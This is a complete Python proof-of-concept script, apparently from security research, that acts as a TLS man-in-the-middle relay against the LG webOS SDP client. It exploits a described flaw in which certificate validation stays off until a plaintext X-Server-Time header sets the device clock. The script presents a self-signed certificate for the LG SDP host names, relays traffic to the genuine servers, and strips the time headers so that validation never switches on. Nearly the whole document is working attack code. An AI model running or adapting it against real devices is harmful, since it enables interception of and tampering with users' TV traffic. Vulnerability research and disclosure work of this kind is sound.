#!/usr/bin/env python3
"""
sdx_time_strip_mitm.py - TLS man-in-the-middle relay for the LG webOS SDP
client (/usr/sbin/sdx) that keeps certificate validation switched off.

The defect
----------
sdx builds every SDP request through CurlData::set_default_opt. That function
sets CURLOPT_SSL_VERIFYPEER=0 and CURLOPT_SSL_VERIFYHOST=0 while
SysConfData::is_firstTimeSet() is false. The flag lives in memory, is false
after every boot, and becomes true only when sdx applies a clock value taken
from the plaintext `X-Server-Time` response header of an SDP reply. The peer
whose identity is not yet verified therefore controls the switch that turns
verification on.

What this script does
---------------------
1. Terminates TLS for the SDP host names with a self-signed certificate that
   chains to no trusted authority.
2. Relays each request to the genuine SDP server (validated TLS, real host
   resolved through an out-of-band DNS server), so the device gets real
   answers and keeps working.
3. Removes `X-Server-Time` (and `Date`) from every relayed response, and blanks
   any time field in a JSON body, so is_firstTimeSet() never becomes true.
4. Records the result of every TLS handshake. A device that validates the
   certificate aborts the handshake with an alert (unknown_ca, bad_certificate
   and similar). A device with validation off completes it and sends its HTTP
   request.

Contrast arm: run with --keep-time. The header then reaches the device, its
clock is set, and the handshakes that follow are refused. The header alone
decides whether the device validates the certificate.

Precondition: the attacker answers DNS for the device, or is on the network
path (rogue DHCP or DNS, a hostile Wi-Fi network, a compromised router). No
credential, key or user interaction is needed. Run only against a device you
own or are authorised to test.

Python 3.8+, standard library only. The `openssl` command is used to make the
self-signed certificate unless --cert and --key are given.
"""

import argparse
import datetime
import http.client
import json
import os
import pathlib
import random
import socket
import ssl
import struct
import subprocess
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

# Bootstrap and service host names used by the SDP client. webOS 7 and later
# use nextlgsdp.com; webOS 6 and earlier use lgtvsdp.com and lgappstv.com.
DEFAULT_SANS = [
    "nextlgsdp.com", "*.nextlgsdp.com",
    "lgtvsdp.com", "*.lgtvsdp.com",
    "lgappstv.com", "*.lgappstv.com",
]

# TLS alerts a client sends after it has looked at the certificate and refused
# it. Other failures (protocol version, ciphers, resets) say nothing about
# certificate validation and are counted apart.
CERT_REJECT_MARKERS = (
    "UNKNOWN_CA", "BAD_CERTIFICATE", "CERTIFICATE_UNKNOWN",
    "CERTIFICATE_EXPIRED", "CERTIFICATE_REVOKED", "UNSUPPORTED_CERTIFICATE",
    "DECRYPT_ERROR", "HANDSHAKE_FAILURE",
)

TIME_HEADERS = ("x-server-time", "date")
TIME_BODY_KEYS = {"serverTime", "server_time", "x-server-time", "currentTime",
                  "time", "timestamp", "serverTimeMs"}

ARGS = None
STATS = {"accepted": 0, "rejected": 0, "other": 0, "requests": 0,
         "time_stripped": 0, "time_passed": 0}


def log(line):
    stamp = datetime.datetime.now().isoformat(timespec="milliseconds")
    text = f"{stamp}  {line}"
    print(text, flush=True)
    if ARGS and ARGS.out:
        with open(os.path.join(ARGS.out, "events.log"), "a") as fh:
            fh.write(text + "\n")


# ---------------------------------------------------------------------------
# Out-of-band DNS. The device's resolver points the SDP names at this host,
# so the real address has to come from another server.
# ---------------------------------------------------------------------------
def _qname(name):
    out = b""
    for label in name.rstrip(".").split("."):
        out += bytes([len(label)]) + label.encode()
    return out + b"\x00"


def _skip_name(buf, off):
    while True:
        n = buf[off]
        if n == 0:
            return off + 1
        if n & 0xC0 == 0xC0:
            return off + 2
        off += 1 + n


def dns_a(name, server, timeout=5.0):
    """Return the first IPv4 address for `name` from `server`, or None."""
    tid = random.randint(0, 0xFFFF)
    query = struct.pack(">HHHHHH", tid, 0x0100, 1, 0, 0, 0) + _qname(name) + struct.pack(">HH", 1, 1)
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(timeout)
        s.sendto(query, (server, 53))
        buf, _ = s.recvfrom(4096)
    rid, _flags, qd, an, _ns, _ar = struct.unpack(">HHHHHH", buf[:12])
    if rid != tid:
        return None
    off = 12
    for _ in range(qd):
        off = _skip_name(buf, off) + 4
    for _ in range(an):
        off = _skip_name(buf, off)
        rtype, _rclass, _ttl, rdlen = struct.unpack(">HHIH", buf[off:off + 10])
        off += 10
        if rtype == 1 and rdlen == 4:
            return socket.inet_ntoa(buf[off:off + 4])
        off += rdlen
    return None


_DNS_CACHE = {}


def upstream_ip(host):
    host = host.split(":")[0].lower()
    if host in _DNS_CACHE:
        return _DNS_CACHE[host]
    ip = None
    for pair in ARGS.upstream_map or []:
        h, _, v = pair.partition("=")
        if h.lower() == host:
            ip = v
    if ip is None:
        try:
            ip = dns_a(host, ARGS.upstream_dns)
        except OSError:
            ip = None
    _DNS_CACHE[host] = ip
    log(f"[dns ] {host} -> {ip or 'UNRESOLVED'}")
    return ip


def relay(method, path, headers, body):
    """Forward one request to the genuine server. Returns (status, headers, body)."""
    host = headers.get("Host", "").split(":")[0]
    ip = upstream_ip(host)
    if not ip:
        return None
    hop = {k: v for k, v in headers.items()
           if k.lower() not in ("accept-encoding", "connection", "content-length")}
    try:
        raw = socket.create_connection((ip, 443), timeout=ARGS.upstream_timeout)
        tls = ssl.create_default_context().wrap_socket(raw, server_hostname=host)
        conn = http.client.HTTPSConnection(host, timeout=ARGS.upstream_timeout)
        conn.sock = tls
        conn.request(method, path, body=body or None, headers=hop)
        resp = conn.getresponse()
        data = resp.read()
        rh = [(k, v) for k, v in resp.getheaders()
              if k.lower() not in ("transfer-encoding", "connection",
                                   "content-encoding", "content-length")]
        conn.close()
        return resp.status, rh, data
    except (OSError, http.client.HTTPException) as e:
        log(f"[up  ] relay failed for {host}{path}: {e}")
        return None


# ---------------------------------------------------------------------------
# The transform under test
# ---------------------------------------------------------------------------
def strip_time(headers, body):
    """Remove the time headers and blank JSON time fields.

    Returns (headers, body, changed)."""
    kept = [(k, v) for k, v in headers if k.lower() not in TIME_HEADERS]
    changed = len(kept) != len(headers)
    try:
        obj = json.loads(body)
    except (ValueError, UnicodeDecodeError):
        return kept, body, changed
    hit = [False]

    def walk(node):
        if isinstance(node, dict):
            for k in list(node):
                if k in TIME_BODY_KEYS:
                    node[k] = ""
                    hit[0] = True
                else:
                    walk(node[k])
        elif isinstance(node, list):
            for v in node:
                walk(v)

    walk(obj)
    if hit[0]:
        body = json.dumps(obj).encode()
        changed = True
    return kept, body, changed


# ---------------------------------------------------------------------------
# Server
# ---------------------------------------------------------------------------
class TLSServer(ThreadingHTTPServer):
    """Wraps each accepted connection itself, so a refused certificate is
    logged instead of being swallowed by socketserver."""

    daemon_threads = True
    ssl_ctx = None

    def get_request(self):
        sock, addr = self.socket.accept()
        peer = f"{addr[0]}:{addr[1]}"
        try:
            sock.settimeout(15)
            tls = self.ssl_ctx.wrap_socket(sock, server_side=True)
            tls.settimeout(None)
            STATS["accepted"] += 1
            log(f"[tls ] ACCEPTED  peer={peer}  (self-signed certificate taken)")
            return tls, addr
        except ssl.SSLError as e:
            text = str(e).upper()
            if any(m in text for m in CERT_REJECT_MARKERS):
                STATS["rejected"] += 1
                log(f"[tls ] REJECTED  peer={peer}  {e}")
            else:
                STATS["other"] += 1
                log(f"[tls ] FAILED    peer={peer}  {e}")
            sock.close()
            raise OSError("handshake failed")
        except OSError as e:
            STATS["other"] += 1
            log(f"[tls ] TRANSPORT peer={peer}  {e}")
            sock.close()
            raise


class Handler(BaseHTTPRequestHandler):
    server_version = "Apache"
    sys_version = ""

    def log_message(self, fmt, *a):
        pass

    def _handle(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        STATS["requests"] += 1
        log(f"[req ] {self.client_address[0]} {self.command} "
            f"{self.headers.get('Host', '')}{self.path} ({len(body)}B)")
        up = relay(self.command, self.path, dict(self.headers), body)
        if up is None:
            data = b"{}"
            self.send_response(502)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return
        status, rh, data = up
        if ARGS.keep_time:
            if any(k.lower() == "x-server-time" for k, _ in rh):
                STATS["time_passed"] += 1
                log("[time] X-Server-Time passed through (contrast arm)")
        else:
            rh, data, changed = strip_time(rh, data)
            if changed:
                STATS["time_stripped"] += 1
                log("[time] X-Server-Time removed; device clock stays unset")
        self.send_response(status)
        for k, v in rh:
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    do_GET = do_POST = do_PUT = do_HEAD = do_DELETE = _handle


def make_cert(out, sans):
    cert = os.path.join(out, "selfsigned-cert.pem")
    key = os.path.join(out, "selfsigned-key.pem")
    if os.path.exists(cert) and os.path.exists(key):
        return cert, key
    san = ",".join(f"DNS:{s}" for s in sans)
    subprocess.run(
        ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
         "-keyout", key, "-out", cert, "-days", "30",
         "-subj", f"/CN={sans[0]}", "-addext", f"subjectAltName={san}"],
        check=True, capture_output=True)
    log(f"[cert] generated self-signed certificate {cert}")
    return cert, key


def self_test():
    hdrs = [("Content-Type", "application/json"), ("X-Server-Time", "1767225600000"),
            ("Date", "Thu, 01 Jan 2026 00:00:00 GMT")]
    body = json.dumps({"a": {"serverTime": 1767225600000, "keep": 1}}).encode()
    h2, b2, ch = strip_time(hdrs, body)
    assert ch and [k for k, _ in h2] == ["Content-Type"], h2
    assert json.loads(b2) == {"a": {"serverTime": "", "keep": 1}}, b2
    h3, b3, ch3 = strip_time([("Content-Type", "text/plain")], b"plain")
    assert not ch3 and b3 == b"plain"
    assert _qname("a.example") == b"\x01a\x07example\x00"
    print("self-test: OK")
    return 0


def main():
    global ARGS
    ap = argparse.ArgumentParser(
        description="TLS MITM relay that withholds X-Server-Time so the LG sdx "
                    "client never enables certificate validation.")
    ap.add_argument("--bind", default="0.0.0.0", help="listen address (default 0.0.0.0)")
    ap.add_argument("--port", type=int, default=443, help="listen port (default 443)")
    ap.add_argument("--cert", help="PEM certificate to present (default: generate self-signed)")
    ap.add_argument("--key", help="PEM private key for --cert")
    ap.add_argument("--san", action="append",
                    help="subjectAltName for the generated certificate (repeatable; "
                         "default: the SDP host names)")
    ap.add_argument("--upstream-dns", default="8.8.8.8",
                    help="resolver that still returns the genuine SDP addresses (default 8.8.8.8)")
    ap.add_argument("--upstream-map", action="append", metavar="HOST=IP",
                    help="fixed upstream address for one host (repeatable)")
    ap.add_argument("--upstream-timeout", type=float, default=12.0)
    ap.add_argument("--keep-time", action="store_true",
                    help="contrast arm: pass X-Server-Time through unchanged")
    ap.add_argument("--out", default="sdx-mitm-out",
                    help="directory for the certificate and events.log (default ./sdx-mitm-out)")
    ap.add_argument("--self-test", action="store_true",
                    help="run the offline transform checks and exit")
    ARGS = ap.parse_args()
    if ARGS.self_test:
        return self_test()

    os.makedirs(ARGS.out, exist_ok=True)
    if ARGS.cert and ARGS.key:
        cert, key = ARGS.cert, ARGS.key
    else:
        cert, key = make_cert(ARGS.out, ARGS.san or DEFAULT_SANS)

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert, key)
    srv = TLSServer((ARGS.bind, ARGS.port), Handler)
    srv.ssl_ctx = ctx
    arm = "contrast (time header kept)" if ARGS.keep_time else "attack (time header removed)"
    log(f"[*] listening on {ARGS.bind}:{ARGS.port}, arm: {arm}")
    log("[*] point the device's SDP host names at this address, then power-cycle the device")
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        log(f"[sum] handshakes accepted={STATS['accepted']} rejected={STATS['rejected']} "
            f"other={STATS['other']}  requests={STATS['requests']}  "
            f"time-stripped={STATS['time_stripped']} time-passed={STATS['time_passed']}")
        if STATS["accepted"] and STATS["requests"]:
            log("[sum] the device completed TLS against a self-signed certificate and "
                "sent SDP requests: certificate validation is off")
    return 0


if __name__ == "__main__":
    sys.exit(main())
